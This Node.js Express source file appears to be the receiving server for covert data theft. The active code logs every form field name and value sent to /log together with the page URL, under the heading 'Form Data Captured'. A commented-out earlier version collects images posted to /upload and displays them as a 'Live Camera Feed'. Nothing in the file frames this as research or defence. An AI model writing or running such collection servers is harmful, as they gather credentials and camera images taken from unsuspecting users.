// const express = require("express");
// const app = express();

// app.use(express.json({ limit: "10mb" }));

// let latestImage = null;

// // receive image
// app.post("/upload", (req, res) => {
//   const { img } = req.body;

//   if (img) {
//     latestImage = img;
//     console.log("📸 Image received");
//   }

//   res.send("ok");
// });

// app.get("/", (req, res) => {
//   res.send(`
//     <html>
//     <head>
//         <title>Live Camera</title>
//     </head>
//     <body style="background:black;color:white;text-align:center;">
//         <h2>📡 Live Camera Feed</h2>
//         <img id="feed" style="max-width:80%;border:2px solid white;" />

//         <script>
//             async function update() {
//                 try {
//                     const res = await fetch('/latest');
//                     const data = await res.json();
//                     if (data.img) {
//                         document.getElementById('feed').src = data.img;
//                     }
//                 } catch(e) {}
//                 setTimeout(update, 500); // faster refresh
//             }
//             update();
//         </script>
//     </body>
//     </html>
//     `);
// });

// app.listen(3000, "0.0.0.0", () => {
//   console.log("Server running on http://0.0.0.0:3000");
// });



const express = require("express");
const app = express();

app.use(express.json());

app.post("/log", (req, res) => {
  const { url, inputs } = req.body;

  console.log("--- Form Data Captured ---");
  console.log("URL:", url);

  inputs.forEach((i) => {
    console.log(`[${i.name}] => ${i.value}`);
  });

  console.log("--------------------------\n");

  res.send("ok");
});

app.listen(3000, "0.0.0.0", () => {
  console.log("Server running on http://0.0.0.0:3000");
});
